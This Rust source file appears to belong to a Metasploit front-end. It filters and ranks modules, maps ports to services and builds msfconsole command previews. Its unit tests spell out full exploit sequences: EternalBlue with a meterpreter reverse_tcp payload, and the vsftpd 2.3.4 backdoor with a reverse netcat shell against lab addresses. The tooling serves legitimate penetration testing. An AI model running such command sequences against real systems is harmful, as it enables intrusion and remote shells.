//! Module search filtering and msfconsole command preview.

use std::collections::BTreeMap;

/// Maximum number of results `filter_modules` returns, to keep list widgets usable.
pub const MAX_RESULTS: usize = 500;

/// Case-insensitive substring filter; an empty term matches everything. Capped at [`MAX_RESULTS`].
pub fn filter_modules<'a, S: AsRef<str>>(names: &'a [S], term: &str) -> Vec<&'a str> {
    let term = term.to_lowercase();
    names
        .iter()
        .map(AsRef::as_ref)
        .filter(|n| term.is_empty() || n.to_lowercase().contains(&term))
        .take(MAX_RESULTS)
        .collect()
}

/// Suggestions returned per request.
pub const MAX_SUGGESTIONS: usize = 15;

/// Higher is better; unknown ranks sort last.
pub fn rank_score(rank: &str) -> u8 {
    match rank {
        "excellent" => 6,
        "great" => 5,
        "good" => 4,
        "normal" => 3,
        "average" => 2,
        "low" => 1,
        _ => 0,
    }
}

/// `(full name, rank)` pairs deduplicated by name (first rank wins), best rank first, then
/// by name, capped at [`MAX_SUGGESTIONS`].
pub fn rank_suggestions(hits: impl IntoIterator<Item = (String, String)>) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    for (name, rank) in hits {
        if !out.iter().any(|(n, _)| *n == name) {
            out.push((name, rank));
        }
    }
    out.sort_by(|a, b| {
        rank_score(&b.1)
            .cmp(&rank_score(&a.1))
            .then_with(|| a.0.cmp(&b.0))
    });
    out.truncate(MAX_SUGGESTIONS);
    out
}

/// Common service name of a well-known TCP port, or `""` (console portscan reports no names).
pub fn port_service(port: u16) -> &'static str {
    match port {
        21 => "ftp",
        22 => "ssh",
        23 => "telnet",
        25 => "smtp",
        53 => "dns",
        80 | 8000 | 8080 => "http",
        110 => "pop3",
        139 | 445 => "smb",
        143 => "imap",
        443 => "https",
        1433 => "mssql",
        3306 => "mysql",
        3389 => "rdp",
        5432 => "postgres",
        5900 => "vnc",
        6379 => "redis",
        _ => "",
    }
}

/// Search terms for a service: the product word of `info` (`"OpenSSH 8.2"` gives `openssh`)
/// when there is one, else the service name. Empty and `unknown` names yield no term.
pub fn suggest_terms(service: &str, info: &str) -> Vec<String> {
    let product = info
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '-')
        .find(|w| w.len() >= 3 && w.starts_with(|c: char| c.is_ascii_alphabetic()))
        .map(str::to_lowercase);
    let name = service.rsplit('/').next().unwrap_or_default().trim();
    let service = (!name.is_empty() && name != "unknown").then(|| name.to_lowercase());
    product.or(service).into_iter().collect()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ModuleType {
    Exploit,
    Auxiliary,
    Post,
    Payload,
    Encoder,
    Nop,
    Evasion,
}

impl ModuleType {
    pub const ALL: [ModuleType; 7] = [
        Self::Exploit,
        Self::Auxiliary,
        Self::Post,
        Self::Payload,
        Self::Encoder,
        Self::Nop,
        Self::Evasion,
    ];

    /// The msfconsole / RPC directory name, e.g. `"exploit"`.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Exploit => "exploit",
            Self::Auxiliary => "auxiliary",
            Self::Post => "post",
            Self::Payload => "payload",
            Self::Encoder => "encoder",
            Self::Nop => "nop",
            Self::Evasion => "evasion",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        Self::ALL.into_iter().find(|t| t.as_str() == s)
    }

    /// Whether this module type takes a `PAYLOAD`.
    pub fn takes_payload(self) -> bool {
        matches!(self, Self::Exploit | Self::Evasion)
    }
}

/// A chosen payload and its own options (LHOST, LPORT, ...).
#[derive(Debug, Clone, Copy)]
pub struct PayloadChoice<'a> {
    pub name: &'a str,
    pub options: &'a BTreeMap<String, String>,
}

/// `fullname` without its leading `<type>/`, whether or not it carried one.
pub fn bare_name(module_type: ModuleType, fullname: &str) -> &str {
    fullname
        .strip_prefix(module_type.as_str())
        .and_then(|r| r.strip_prefix('/'))
        .unwrap_or(fullname)
}

/// Module options merged with the payload's own (msfconsole shares one datastore).
///
/// On a key clash the payload value wins; empty values are skipped; a `PAYLOAD` entry is
/// dropped when a payload is given (the caller sets it from the payload name). `payload` is
/// ignored for module types that take none.
pub fn merged_options(
    module_type: ModuleType,
    options: &BTreeMap<String, String>,
    payload: Option<PayloadChoice<'_>>,
) -> BTreeMap<String, String> {
    let payload = payload.filter(|_| module_type.takes_payload());
    let payload_opts = payload.iter().flat_map(|p| p.options.iter());
    options
        .iter()
        .chain(payload_opts)
        .filter(|(k, v)| !v.is_empty() && !(payload.is_some() && k.eq_ignore_ascii_case("PAYLOAD")))
        .map(|(k, v)| (k.clone(), v.clone()))
        .collect()
}

/// Builds the msfconsole-equivalent command list for the preview pane.
///
/// `fullname` may be bare (`windows/smb/x`) or already type-prefixed
/// (`exploit/windows/smb/x`, what msfrpcd returns); the prefix appears exactly once.
/// Options are merged as in [`merged_options`].
pub fn build_commands(
    module_type: ModuleType,
    fullname: &str,
    options: &BTreeMap<String, String>,
    payload: Option<PayloadChoice<'_>>,
) -> Vec<String> {
    let ty = module_type.as_str();
    let mut lines = vec![format!("use {ty}/{}", bare_name(module_type, fullname))];
    if let Some(p) = payload.filter(|_| module_type.takes_payload()) {
        lines.push(format!("set PAYLOAD {}", p.name));
    }
    lines.extend(
        merged_options(module_type, options, payload)
            .into_iter()
            .map(|(k, v)| format!("set {k} {v}")),
    );
    lines.push(
        if module_type == ModuleType::Exploit {
            "exploit"
        } else {
            "run"
        }
        .into(),
    );
    lines
}

#[cfg(test)]
mod tests {
    use super::*;

    fn opts(items: &[(&str, &str)]) -> BTreeMap<String, String> {
        items
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect()
    }

    #[test]
    fn filter() {
        let names = [
            "exploit/windows/smb/ms17_010_eternalblue",
            "exploit/multi/handler",
            "auxiliary/scanner/smb/smb_version",
        ];
        assert_eq!(filter_modules(&names, ""), names);
        assert_eq!(filter_modules(&names, "ETERNAL"), [names[0]]);
        assert_eq!(filter_modules(&names, "smb"), [names[0], names[2]]);
        assert!(filter_modules(&names, "nope").is_empty());
    }

    #[test]
    fn filter_caps_at_500() {
        let names: Vec<String> = (0..800).map(|i| format!("exploit/x/m{i}")).collect();
        assert_eq!(filter_modules(&names, "").len(), MAX_RESULTS);
        assert_eq!(filter_modules(&names, "m7").len(), 111); // m7, m70-79, m700-799
    }

    #[test]
    fn module_types_roundtrip() {
        for t in ModuleType::ALL {
            assert_eq!(ModuleType::parse(t.as_str()), Some(t));
        }
        assert_eq!(ModuleType::parse("bogus"), None);
        let names: Vec<_> = ModuleType::ALL.iter().map(|t| t.as_str()).collect();
        for want in ["exploit", "auxiliary", "post", "payload", "encoder", "nop"] {
            assert!(names.contains(&want));
        }
    }

    #[test]
    fn preview_basic() {
        let o = opts(&[("RHOSTS", "10.0.0.1"), ("RPORT", "445"), ("EMPTY", "")]);
        let none = opts(&[]);
        let p = PayloadChoice {
            name: "windows/x64/meterpreter/reverse_tcp",
            options: &none,
        };
        let c = build_commands(
            ModuleType::Exploit,
            "windows/smb/ms17_010_eternalblue",
            &o,
            Some(p),
        );
        assert_eq!(
            c,
            [
                "use exploit/windows/smb/ms17_010_eternalblue",
                "set PAYLOAD windows/x64/meterpreter/reverse_tcp",
                "set RHOSTS 10.0.0.1",
                "set RPORT 445",
                "exploit"
            ]
        );
    }

    #[test]
    fn non_exploit_runs_and_ignores_payload() {
        let none = opts(&[]);
        let p = PayloadChoice {
            name: "ignored",
            options: &none,
        };
        let aux = build_commands(
            ModuleType::Auxiliary,
            "scanner/smb/smb_version",
            &opts(&[("RHOSTS", "x")]),
            Some(p),
        );
        assert_eq!(aux.last().map(String::as_str), Some("run"));
        assert!(!aux.iter().any(|c| c.contains("PAYLOAD")));
    }

    #[test]
    fn bug1_no_double_prefix() {
        let none = opts(&[]);
        for full in [
            "exploit/multi/samba/usermap_script",
            "multi/samba/usermap_script",
        ] {
            let c = build_commands(ModuleType::Exploit, full, &none, None);
            assert_eq!(c[0], "use exploit/multi/samba/usermap_script");
        }
        // A bare name that merely starts with the type text is not stripped.
        let c = build_commands(ModuleType::Post, "postgres/x", &none, None);
        assert_eq!(c[0], "use post/postgres/x");
    }

    #[test]
    fn bug2_payload_options_are_merged() {
        let module = opts(&[("RHOSTS", "192.168.26.140"), ("LPORT", "1111")]);
        let pay = opts(&[("LHOST", "192.168.26.1"), ("LPORT", "4444"), ("EMPTY", "")]);
        let c = build_commands(
            ModuleType::Exploit,
            "exploit/unix/ftp/vsftpd_234_backdoor",
            &module,
            Some(PayloadChoice {
                name: "cmd/unix/reverse_netcat",
                options: &pay,
            }),
        );
        assert_eq!(
            c,
            [
                "use exploit/unix/ftp/vsftpd_234_backdoor",
                "set PAYLOAD cmd/unix/reverse_netcat",
                "set LHOST 192.168.26.1",
                "set LPORT 4444", // payload value wins, emitted once
                "set RHOSTS 192.168.26.140",
                "exploit"
            ]
        );
    }

    #[test]
    fn payload_key_in_options_not_duplicated() {
        let none = opts(&[]);
        let o = opts(&[("PAYLOAD", "stale")]);
        let c = build_commands(
            ModuleType::Exploit,
            "a/b",
            &o,
            Some(PayloadChoice {
                name: "p/q",
                options: &none,
            }),
        );
        assert_eq!(c.iter().filter(|l| l.contains("PAYLOAD")).count(), 1);
    }

    #[test]
    fn suggestions_are_deduped_ranked_and_capped() {
        let hit = |n: &str, r: &str| (n.to_owned(), r.to_owned());
        let out = rank_suggestions([
            hit("exploit/b", "good"),
            hit("exploit/a", "good"),
            hit("exploit/c", "excellent"),
            hit("exploit/b", "excellent"),
            hit("exploit/d", ""),
        ]);
        let names: Vec<&str> = out.iter().map(|h| h.0.as_str()).collect();
        assert_eq!(names, ["exploit/c", "exploit/a", "exploit/b", "exploit/d"]);
        let many = (0..40).map(|i| (format!("exploit/m{i}"), "normal".to_owned()));
        assert_eq!(rank_suggestions(many).len(), MAX_SUGGESTIONS);
    }

    #[test]
    fn well_known_ports() {
        assert_eq!(port_service(445), "smb");
        assert_eq!(port_service(31337), "");
    }

    #[test]
    fn terms_prefer_product_over_service() {
        assert_eq!(suggest_terms("ssh", "OpenSSH 8.2p1 Ubuntu"), ["openssh"]);
        assert_eq!(suggest_terms("ftp", "vsftpd 2.3.4"), ["vsftpd"]);
        assert_eq!(suggest_terms("tcp/http", ""), ["http"]);
        assert_eq!(suggest_terms("http", "2.4"), ["http"]);
        assert!(suggest_terms("unknown", "").is_empty());
        assert!(suggest_terms("", "").is_empty());
    }
}
